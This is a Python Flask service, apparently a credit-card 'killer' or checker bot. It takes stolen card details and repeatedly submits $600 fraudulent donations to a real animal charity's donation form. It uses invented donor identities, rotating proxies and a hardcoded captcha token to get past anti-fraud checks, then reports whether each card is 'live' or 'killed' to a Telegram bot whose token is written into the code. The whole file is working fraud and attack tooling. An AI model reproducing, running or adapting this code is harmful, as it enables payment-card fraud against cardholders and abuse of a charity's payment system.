from flask import Flask, request, jsonify
import requests
import re
import threading
import random
import time

app = Flask(__name__)
BOT_TOKEN = '8583647830:AAHnab83znJqAuOJLWcbC5dqUoV28BMXIsA'
TELEGRAM_API_URL = f"https://api.telegram.org/bot{BOT_TOKEN}/editMessageText"

PROXY_LIST = [
    "152.232.163.160:8800",
    "38.154.163.39:8800",
]

FAKE_DETAILS_POOL = [
    {"first": "John", "last": "Smith", "address": "123 Oak St", "city": "Springfield", "state": "IL", "zip": "62704"},
    {"first": "Emily", "last": "Jones", "address": "456 Maple Ave", "city": "Riverside", "state": "CA", "zip": "92501"},
    {"first": "Michael", "last": "Williams", "address": "789 Pine Ln", "city": "Georgetown", "state": "TX", "zip": "78626"},
    {"first": "Jessica", "last": "Brown", "address": "101 Elm Ct", "city": "Franklin", "state": "TN", "zip": "37064"},
    {"first": "David", "last": "Davis", "address": "212 Birch Rd", "city": "Madison", "state": "WI", "zip": "53703"},
    {"first": "Sarah", "last": "Miller", "address": "333 Cedar Blvd", "city": "Phoenix", "state": "AZ", "zip": "85001"},
    {"first": "James", "last": "Wilson", "address": "444 Spruce Way", "city": "Denver", "state": "CO", "zip": "80202"},
    {"first": "Jennifer", "last": "Moore", "address": "555 Redwood Dr", "city": "Portland", "state": "OR", "zip": "97201"},
    {"first": "Robert", "last": "Taylor", "address": "666 Aspen Pl", "city": "Seattle", "state": "WA", "zip": "98101"},
    {"first": "Mary", "last": "Anderson", "address": "777 Willow St", "city": "Boston", "state": "MA", "zip": "02108"},
    {"first": "William", "last": "Thomas", "address": "888 Poplar Ave", "city": "Miami", "state": "FL", "zip": "33101"},
    {"first": "Patricia", "last": "Jackson", "address": "999 Magnolia Ct", "city": "Atlanta", "state": "GA", "zip": "30303"},
    {"first": "Richard", "last": "White", "address": "111 Sycamore Rd", "city": "Chicago", "state": "IL", "zip": "60601"},
    {"first": "Linda", "last": "Harris", "address": "222 Dogwood Ln", "city": "Dallas", "state": "TX", "zip": "75201"},
    {"first": "Charles", "last": "Martin", "address": "321 Holly Blvd", "city": "Los Angeles", "state": "CA", "zip": "90001"},
]

def get_random_details(): 
    return random.choice(FAKE_DETAILS_POOL)

def get_random_email(first_name, last_name):
    domain = random.choice(["gmail.com", "yahoo.com", "outlook.com", "proton.me"])
    return f"{first_name.lower()}.{last_name.lower()}{random.randint(100, 999)}@{domain}"

def get_proxy_from_list(proxy_list):
    if not proxy_list: 
        return None
    proxy_str = random.choice(proxy_list)
    return {'http': f'http://{proxy_str}', 'https': f'http://{proxy_str}'}

def run_single_kill_attempt(session, cc, mm, yy, cvv, proxy):
    """Run a single kill attempt"""
    try:
        # First request to get springboard fraud token
        headers1 = {
            'authority': 'secure.farmsanctuary.org',
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'accept-language': 'en-LK,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://secure.farmsanctuary.org',
            'referer': 'https://secure.farmsanctuary.org/donate',
            'sec-ch-ua': '"Not-A.Brand";v="99", "Chromium";v="124"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
            'x-requested-with': 'XMLHttpRequest',
        }

        data1 = {
            'js_module': 'springboard_fraud',
            'js_callback': 'get_token',
            'form_id': 'webform_client_form_442',
        }

        # Get cookies first
        session.get('https://secure.farmsanctuary.org/donate', proxies=proxy, timeout=30)
        
        # Get fraud token
        response1 = session.post(
            'https://secure.farmsanctuary.org/js/springboard_fraud/get_token',
            headers=headers1,
            data=data1,
            proxies=proxy,
            timeout=30
        )
        
        fraud_token = response1.text.strip('"') if response1.text else "xf4YcJ8OKAG6YHXlfYmho-l2Wy4eLY4Vt44qap4jrZA"

        # Get random details for the donation
        details = get_random_details()
        email = get_random_email(details['first'], details['last'])
        
        # Prepare the final form data
        files = {
            'submitted[donation][recurs_monthly]': (None, 'NO_RECURR'),
            'submitted[donation][amount]': (None, 'other'),
            'submitted[donation][other_amount]': (None, '600.00'),
            'submitted[donation][recurring_amount]': (None, '25'),
            'submitted[donation][recurring_other_amount]': (None, ''),
            'submitted[donor_information][first_name]': (None, details['first']),
            'submitted[donor_information][last_name]': (None, details['last']),
            'submitted[donor_information][mail]': (None, email),
            'submitted[donor_information][email_opt_in][1]': (None, '1'),
            'submitted[donor_information][mobile_phone]': (None, '(919) 555-8247'),
            'submitted[donor_information][phone_opt_in][1]': (None, '1'),
            'submitted[billing_information][address]': (None, details['address']),
            'submitted[billing_information][address_line_2]': (None, ''),
            'submitted[billing_information][city]': (None, details['city']),
            'submitted[billing_information][state]': (None, details['state']),
            'submitted[billing_information][zip]': (None, details['zip']),
            'submitted[billing_information][country]': (None, 'US'),
            'captcha_sid': (None, '120886'),
            'captcha_token': (None, '29658763f1f1b586c092329a06f448ca'),
            'captcha_response': (None, 'Google no captcha'),
            'g-recaptcha-response': (None, '0cAFcWeA6ZtEq6qvixZKynY07PdFh3MoTkP9QuyqwU5kD7ihrdg3_3cglkZjw_eIdJPC8FQDPBXhTKgzlhe-pmS1N_zbiteBHbkzqkwKxXLqZ0ue4Q3Av077PFvgCWppi9y9gCo_t0TPxU8EXkEC03QQFdy5WqNIajpHrrofJSAODuujViuMB42qN3Bt4n9gEEDfqad6mnVTRUl3SxRWwMUd5OIFP1fCSi6eLIEOvmt5XN1gEc9MCs_qrwueu9RH4n3XD-5sWbCQypkXPrO3wjWjWUKvj7K6XtWid_EmdavLW70SOdRKnaJf0gAU3ZmUBay_fBb7VxuOuI2F5UfynHOA0yolD2rAkRearSWaeO1fj0poFHNkIZR-yYwu02lU5V0f_WRZCNxjcgqEqdxKlYlYwz15-F7TmR83-NW3D8PBoRnUJm4_JN_xLgJwQtL1HR5teYDTlgx5zjFHoRfXD4HchbyXKDORkIoeAb39JSeBIIGqFmQpqI4U7jQYFAzpWKjI2kjM54PYzBwM8IMdbK12gjLSxFVhhf5WgRYuiSygGlRLF1wGLJXjdPh6h3d7wxO2EFco6-WU5Gzc1_ercyWhfViWBJq8iJAhlKQIwpDi1jYZLs0-8NMbnxvrzcoo9YniLQkdrq3szjHRhYR22NwlNB8eZ3tZ5PdI6hd0qn4ghvBS2NUcVmP-q9ZzowsqNrEf76q4dYg5zy_L5Hl3YIjYbUWstT8pUoJAqpeCmbEJZaD0xqnOLZtkgqm9yL05Dw2P-QL3RX1lz0xdnxTEyAC_YxD0NtZAlKKZ5VgWdeK0Vm4hddT7xp238aWxvKReYMXOtUopjrELcg659D9-0liM6An4QKJ8y5NiSMtwlmXaOmW508i_TjrXBjoZ7I9sonCPCut6IVLhCk-oNah4W0nQ2BLcs0q0mueO7yo0Zq_ZfnFb5FPmgFaXx7MkQ2GcGQ0Z7T8GMBMYrElmLpUQm9hz3hyz5ZbRvwthFdAyzD9TFjE4gcwSfVw4kZgsfCvV3qp_sDxmpYImoOVR3LhX7dOtqRCQJS56V3BuTZrvB8KOwkIyMW1TGkT4ZNdj2MwWd5ukgZBXrBxIQV8oRFK84iVet0RA7xh8MaEHRVN5t_ArN2RIVt38j6TYOidPXKWHA1bY_CxpaUfOjGDa42ZXtlShaHJZcuHJEbhQgBKx-uHkH15L8JUIIjsKiHJXT58Qf3NoaQs7FoEl9F5k92MNwAQmv5P506nHr6qD7dyvmdYyjaPpq0gsBu9UCRDp_bEUAO8gkrHg6xWLSRMYJnbOMEVNyZbDdpUIo1sHDt74-Zyupu4mZ0WT4h4EPnETXOEmXA-hMCxW9_Q2_2qv78pSralMBDNNGOcTQhNgzAeNL_hJGR_NVYgBKwkuYAE4mkDBFp1vJpWOYiC_mKLDKtBdaumsacYbLj2F4u58QKVWcu68Fm310oK9SJZSIKaSJ2f3BNumASje0XlQ4dZPz3Pb9Jq-QkN9tbRXHBDn7VZWGWMvJRp3tZKWWuQ4ZEo9aJg9k9bwQPpEXwHKico_umpfuyTkXDZDsnfQ__WKnyoqVQY2O0PIy-oA40Rd91t02BQLSdLSJG4A3kzsTsZEh06S1ZZsBit0GZrgialF_rjCqYz5XmUO6elFuSgVq2jGPzQ18Gh6u_-CNJGK0Yb1BIzhjel7FMxr_MuARTj_aFec0dDRU75Uy1YnZJAoT6m0OJPkiyx3P9THVPNNVeVs5nLF9Jh3Abl0DYEC88N3wiie15uJbDtrWBHbA8IVES7BfFtY5L65c1Cbh9ZnjS_n0Wlc5j5Ork2Kcu8LwKJNFt1dYwmZF4oL14jYFc0n5GplDmJMcDUZ91p0w9KIbIC1wpPsRNZvRqRVNGy-Ore6JReXtd7432GE2FWCmpTO-PCAwmI_ighN0ltsjfuzGsVXKFeU_NVe2_-oedTi6fqHtO9HDTCY9Ci4H75_U3EDteji0zRJv9imynhPTr6PmPmkq3g2_I3wuG8DAwUdzCPqUoTfyTuY4ia3vzl9DCH3gITWdAkC0Ayq7_EXpXxqOa-m5UI94t6nwHiKN9F_LbkWaipONrxY1SP5PBTBWegtibGPzLkA7hgq5mW_VWh8UNuXRnPDnkJKegimLQs4hLj_hT-Gk1ZB8f8ckzIdXI2daBQszJ0OITlWlp4T8vWbR_d2xnwZS8c8ulBQHGvFEGxbvB2qgdg5btacP7ShDWmVk'),
            'captcha_cacheable': (None, '1'),
            'submitted[payment_information][payment_method]': (None, 'credit'),
            'submitted[payment_information][processing_fee][1]': (None, '1'),
            'submitted[payment_information][payment_fields][credit][card_number]': (None, cc),
            'submitted[payment_information][payment_fields][credit][expiration_date][card_expiration_month]': (None, str(int(mm))),
            'submitted[payment_information][payment_fields][credit][expiration_date][card_expiration_year]': (None, f'20{yy}' if len(yy) == 2 else yy),
            'submitted[payment_information][payment_fields][credit][card_cvv]': (None, cvv),
            'submitted[payment_information][payment_fields][credit][card_type]': (None, ''),
            'submitted[payment_information][payment_fields][credit][account_name][credit]': (None, 'FARMSANCTUARY DONATION'),
            'submitted[payment_information][payment_fields][credit][radar_session]': (None, 'rse_1T99haD3fa3PMFml8cbA4tqo'),
            'submitted[payment_information][processing_fee_amount]': (None, '18.00'),
            'form_build_id': (None, 'form-5uEFpdEnugCRGFE0CPD2CoIWraDt1qE_kHY1HZlxy5E'),
            'form_id': (None, 'webform_client_form_442'),
            'springboard_fraud_token': (None, fraud_token),
            'springboard_fraud_js_detect': (None, '1'),
        }

        final_headers = {
            'authority': 'secure.farmsanctuary.org',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'en-LK,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
            'origin': 'https://secure.farmsanctuary.org',
            'referer': 'https://secure.farmsanctuary.org/donate',
            'sec-ch-ua': '"Not-A.Brand";v="99", "Chromium";v="124"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
        }

        final_response = session.post('https://secure.farmsanctuary.org/donate', headers=final_headers, files=files, proxies=proxy, timeout=30)
        html_text = final_response.text
        match = re.search(r'<div class="messages error.*?>(.*?)</div>', html_text, re.DOTALL)
        if match:
            error_text = re.sub('<[^<]+?>', '', match.group(1)).strip()
            return {"status": "Declined", "response": error_text}
        elif "Thank you for your gift" in html_text:
            return {"status": "Approved", "response": "Donation successful. Card is live."}
        else:
            return {"status": "Declined", "response": "Unknown response from website."}
    except requests.exceptions.ProxyError:
        return {"status": "Proxy Error", "response": "The proxy failed to connect."}
    except requests.exceptions.RequestException as e:
        return {"status": "Network Error", "response": f"A network error occurred: {str(e)}"}
    except Exception as e:
        return {"status": "Error", "response": f"Unexpected error: {str(e)}"}

def get_bin_info(bin_number):
    try:
        response = requests.get(f'https://bins.antipublic.cc/bins/{bin_number}', timeout=5)
        return response.json() if response.status_code == 200 else {}
    except Exception: 
        return {}

def background_task(chat_id, message_id, full_cc_string):
    session = requests.Session()
    final_status = "Card Not Killed"
    last_response = ""
    try:
        cc, mm, yy, cvv = full_cc_string.split('|')
    except:
        final_status = "Error"
        last_response = "Invalid card format. Use MM|YY format"
        final_message = f"""<b>Card Killer Result 🔪</b>\n\n<b>𝗖𝗮𝗿𝗱:</b> <code>{full_cc_string}</code>\n<b>𝐒𝐭𝐚𝐭𝐮𝐬:</b> {final_status}\n<b>𝐋𝐚𝐬𝐭 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞:</b> {last_response}"""
        requests.post(TELEGRAM_API_URL, json={'chat_id': chat_id, 'message_id': message_id, 'text': final_message, 'parse_mode': 'HTML'})
        return
        
    available_proxies = PROXY_LIST[:]
    for i in range(1, 16):
        if not available_proxies:
            last_response = "All proxies have failed."
            break
        proxy = get_proxy_from_list(available_proxies)
        check_result = run_single_kill_attempt(session, cc, mm, yy, cvv, proxy)
        status = check_result.get('status')
        response_message = check_result.get('response', 'No response.')
        last_response = response_message
        
        if status == "Proxy Error" and proxy:
            proxy_str = proxy['http'].split('//')[1] if '//' in proxy['http'] else proxy['http']
            if proxy_str in available_proxies:
                available_proxies.remove(proxy_str)
            continue
            
        if status == "Approved":
            final_status = "Card is Live (Approved)"
            break
            
        if "declined" in response_message.lower():
            final_status = f"Card Killed in {i} attempts."
            break
            
        if "unknown response" in response_message.lower():
            final_status = f"Card Killed in {i} attempts (Unknown Response)."
            break
            
        if i == 15:
            final_status = "Card Not Killed after 15 attempts."
            
        time.sleep(2)
        
    bin_info = get_bin_info(cc[:6])
    brand = bin_info.get('brand', 'U')
    card_type = bin_info.get('type', 'U')
    country = bin_info.get('country_name', 'U')
    country_flag = bin_info.get('country_flag', '')
    bank = bin_info.get('bank', 'U')
    
    final_message = f"""<b>Card Killer Result 🔪</b>\n\n<b>𝗖𝗮𝗿𝗱:</b> <code>{full_cc_string}</code>\n<b>𝐒𝐭𝐚𝐭𝐮𝐬:</b> {final_status}\n<b>𝐋𝐚𝐬𝐭 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞:</b> {last_response}\n\n<b>𝗜𝗻𝗳𝗼:</b> {brand} - {card_type}\n<b>𝐈𝐬𝐬𝐮𝐞𝐫:</b> {bank}\n<b>𝐂𝐨𝐮𝐧𝐭𝐫𝐲:</b> {country} {country_flag}"""
    
    try:
        requests.post(TELEGRAM_API_URL, json={'chat_id': chat_id, 'message_id': message_id, 'text': final_message, 'parse_mode': 'HTML'})
    except:
        pass

@app.route('/kill', methods=['POST'])
def kill_endpoint():
    data = request.get_json()
    if not data or 'card' not in data:
        return jsonify({"error": "Missing card data."}), 400
    if 'chat_id' not in data or 'message_id' not in data:
        return jsonify({"error": "Missing chat_id or message_id."}), 400
        
    thread = threading.Thread(target=background_task, args=(data['chat_id'], data['message_id'], data['card']))
    thread.daemon = True
    thread.start()
    return jsonify({"status": "Kill process started in background."})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=10000, debug=False)
